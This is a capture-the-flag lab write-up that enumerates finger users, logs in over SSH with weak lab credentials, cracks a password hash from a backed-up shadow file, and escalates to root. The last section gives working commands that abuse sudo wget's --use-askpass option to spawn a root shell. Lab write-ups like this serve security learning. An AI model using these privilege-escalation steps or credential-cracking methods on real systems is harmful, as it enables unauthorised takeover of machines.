IP: 10.129.149.56

nmap:
```
PORT    STATE SERVICE REASON         VERSION
79/tcp  open  finger? syn-ack ttl 59
|_finger: No one logged on\x0D
| fingerprint-strings: 
|   GenericLines: 
|     No one logged on
|   GetRequest: 
|     Login Name TTY Idle When Where
|     HTTP/1.0 ???
|   HTTPOptions: 
|     Login Name TTY Idle When Where
|     HTTP/1.0 ???
|     OPTIONS ???
|   Help: 
|     Login Name TTY Idle When Where
|     HELP ???
|   RTSPRequest: 
|     Login Name TTY Idle When Where
|     OPTIONS ???
|     RTSP/1.0 ???
|   SSLSessionReq, TerminalServerCookie: 
|_    Login Name TTY Idle When Where
111/tcp open  rpcbind syn-ack ttl 63 2-4 (RPC #100000)
515/tcp open  printer syn-ack ttl 59
1 service unrecognized despite returning data. If you know the service/version, please submit the following fingerprint at https://nmap.org/cgi-bin/submit.cgi?new-service :
SF-Port79-TCP:V=7.991%I=7%D=12/13%Time=6B1F3268%P=x86_64-pc-linux-gnu%r(Ge
SF:nericLines,12,"No\x20one\x20logged\x20on\r\n")%r(GetRequest,93,"Login\x
SF:20\x20\x20\x20\x20\x20\x20Name\x20\x20\x20\x20\x20\x20\x20\x20\x20\x20\
SF:x20\x20\x20\x20\x20TTY\x20\x20\x20\x20\x20\x20\x20\x20\x20Idle\x20\x20\
SF:x20\x20When\x20\x20\x20\x20Where\r\n/\x20\x20\x20\x20\x20\x20\x20\x20\x
SF:20\x20\x20\x20\x20\x20\x20\x20\x20\x20\x20\x20\x20\?\?\?\r\nGET\x20\x20
SF:\x20\x20\x20\x20\x20\x20\x20\x20\x20\x20\x20\x20\x20\x20\x20\x20\x20\?\
SF:?\?\r\nHTTP/1\.0\x20\x20\x20\x20\x20\x20\x20\x20\x20\x20\x20\x20\x20\x2
SF:0\?\?\?\r\n")%r(Help,5D,"Login\x20\x20\x20\x20\x20\x20\x20Name\x20\x20\
SF:x20\x20\x20\x20\x20\x20\x20\x20\x20\x20\x20\x20\x20TTY\x20\x20\x20\x20\
SF:x20\x20\x20\x20\x20Idle\x20\x20\x20\x20When\x20\x20\x20\x20Where\r\nHEL
SF:P\x20\x20\x20\x20\x20\x20\x20\x20\x20\x20\x20\x20\x20\x20\x20\x20\x20\x
SF:20\?\?\?\r\n")%r(HTTPOptions,93,"Login\x20\x20\x20\x20\x20\x20\x20Name\
SF:x20\x20\x20\x20\x20\x20\x20\x20\x20\x20\x20\x20\x20\x20\x20TTY\x20\x20\
SF:x20\x20\x20\x20\x20\x20\x20Idle\x20\x20\x20\x20When\x20\x20\x20\x20Wher
SF:e\r\n/\x20\x20\x20\x20\x20\x20\x20\x20\x20\x20\x20\x20\x20\x20\x20\x20\
SF:x20\x20\x20\x20\x20\?\?\?\r\nHTTP/1\.0\x20\x20\x20\x20\x20\x20\x20\x20\
SF:x20\x20\x20\x20\x20\x20\?\?\?\r\nOPTIONS\x20\x20\x20\x20\x20\x20\x20\x2
SF:0\x20\x20\x20\x20\x20\x20\x20\?\?\?\r\n")%r(RTSPRequest,93,"Login\x20\x
SF:20\x20\x20\x20\x20\x20Name\x20\x20\x20\x20\x20\x20\x20\x20\x20\x20\x20\
SF:x20\x20\x20\x20TTY\x20\x20\x20\x20\x20\x20\x20\x20\x20Idle\x20\x20\x20\
SF:x20When\x20\x20\x20\x20Where\r\n/\x20\x20\x20\x20\x20\x20\x20\x20\x20\x
SF:20\x20\x20\x20\x20\x20\x20\x20\x20\x20\x20\x20\?\?\?\r\nOPTIONS\x20\x20
SF:\x20\x20\x20\x20\x20\x20\x20\x20\x20\x20\x20\x20\x20\?\?\?\r\nRTSP/1\.0
SF:\x20\x20\x20\x20\x20\x20\x20\x20\x20\x20\x20\x20\x20\x20\?\?\?\r\n")%r(
SF:SSLSessionReq,5D,"Login\x20\x20\x20\x20\x20\x20\x20Name\x20\x20\x20\x20
SF:\x20\x20\x20\x20\x20\x20\x20\x20\x20\x20\x20TTY\x20\x20\x20\x20\x20\x20
SF:\x20\x20\x20Idle\x20\x20\x20\x20When\x20\x20\x20\x20Where\r\n\x16\x03\x
SF:20\x20\x20\x20\x20\x20\x20\x20\x20\x20\x20\x20\x20\x20\x20\x20\x20\x20\
SF:x20\x20\?\?\?\r\n")%r(TerminalServerCookie,5D,"Login\x20\x20\x20\x20\x2
SF:0\x20\x20Name\x20\x20\x20\x20\x20\x20\x20\x20\x20\x20\x20\x20\x20\x20\x
SF:20TTY\x20\x20\x20\x20\x20\x20\x20\x20\x20Idle\x20\x20\x20\x20When\x20\x
SF:20\x20\x20Where\r\n\x03\x20\x20\x20\x20\x20\x20\x20\x20\x20\x20\x20\x20
SF:\x20\x20\x20\x20\x20\x20\x20\x20\x20\?\?\?\r\n");
```

from the nmap alone we get a headache,

3 ports

79/tcp finger
111/tcp rpcbind
515/tcp  printer


doing some research on each service we can see the following for finger
![](<images/Pasted image 20261213194156.png>)

given that is a plaintext service we can attempt to talk to it using netcat

```bash
nc 10.129.149.56 79
```

that gets us nowhere 

![](<images/Pasted image 20261213194409.png>)


as a hail mary I type finger in my terminal and see that it is a tool installed in kali linux

![](<images/Pasted image 20261213194444.png>)

as shown above -h is not a flag but we can read its manual to learn about the tool

looking at the synopsis of the finger manual we can see a vague example at proper syntax for the tool

```bash
finger [-lmsp] [user ...] [user@host ...]
```

this means we need a user first, we can try with root to see what kind of information we are going to get from the tool

![](<images/Screenshot 2026-12-13 195123.png>)



after doing some digging we can a pretty cool tool by pentestmonkey writen in perl that will help us enumerate users in the finger service


when its done we can find two interesting users that have a tty of ssh and we might be able to find creds for one of.

![](<images/Pasted image 20261213201619.png>)


In the mean time I went ahead and a ran a full port scan to see if we missed anything on my original port scan


this normally takes a while but I can use --max-retries 0 to make it a lot faster. now that it comes back we can see 2 new ports that our previous scan missed.

6787/tcp http
22022/tcp ssh

now that we can have a http port we can try and look at it.

website:

![](<images/Pasted image 20261213202614.png>)

we can initially see that its asking us to use TLS so we use HTTPs instead of HTTP

![](<images/Pasted image 20261213202704.png>)

we get a solaris dashboard asking for a username, now here we can use the usernames that we found from pentestmonkey's tool

no good we need a password

we can try to run nuclei for any low hanging fruits

that didnt give us nothing but attempting weak password reus we are able to log in as sunny of ssh using his credentions sunny:sunday

![](<images/Pasted image 20261213205433.png>)

doing some enumeration in the box we can see /backup in the root directory we can find a two backups and one looks like its a backup of the /etc/shadow file we can read them and find sammy's hash
![](<images/Pasted image 20261213210603.png>)


we can use hashcat to crack it and we get sammy's password

sammy:cooldude!

we can now ssh as sammy now and grab the user flag

![](<images/Pasted image 20261213210740.png>)


we can do privesc now to root and we run sudo -l to see what we can do and we see we can run wget as root

![](<images/Pasted image 20261213210833.png>)

looking at GTFO bins we can use sudo wget to read any file we want and we can use that to grab the root flag


![](<images/Pasted image 20261213211020.png>)

but we cant stop there I need to figure out how to fully take control of the box.

so to fully take control of this box is actually really cool, we need to leverage both users since I found that sammy has no permissions to use touch to create files, there might be other ways to get around this only using sammy but I used both users to root the box


step 1: using sunny we create a file with sunny in his home directory

![](<images/Pasted image 20261213211927.png>)

this will create the file with sunny as the owner and staff for the group 

step 2: still using sunny we change the permissions to 777 so that anyone can write to the file

```bash
chmod 777 shell.sh
```

technically it can also be 770 since sammy is part of the staff group

step 3: last step with sunny is to give the file execution permissions

```bash
chmod +x shell.sh
```


step 4: with sammy we have to add a bash script calling /bin/sh and insert it inside shell.sh:


```bash
echo -e '#!/bin/sh\n/bin/sh 1>&0' > /home/sunny/shell.sh
```


step 5: now that the script is in place and ready to be executed by wget we run the following command:

```bash
sudo wget --use-askpass=/home/sunny/shell.sh 0
```

once that runs it will drop us on sh session as root

![](<images/Pasted image 20261213212517.png>)

and thats the box fully rooted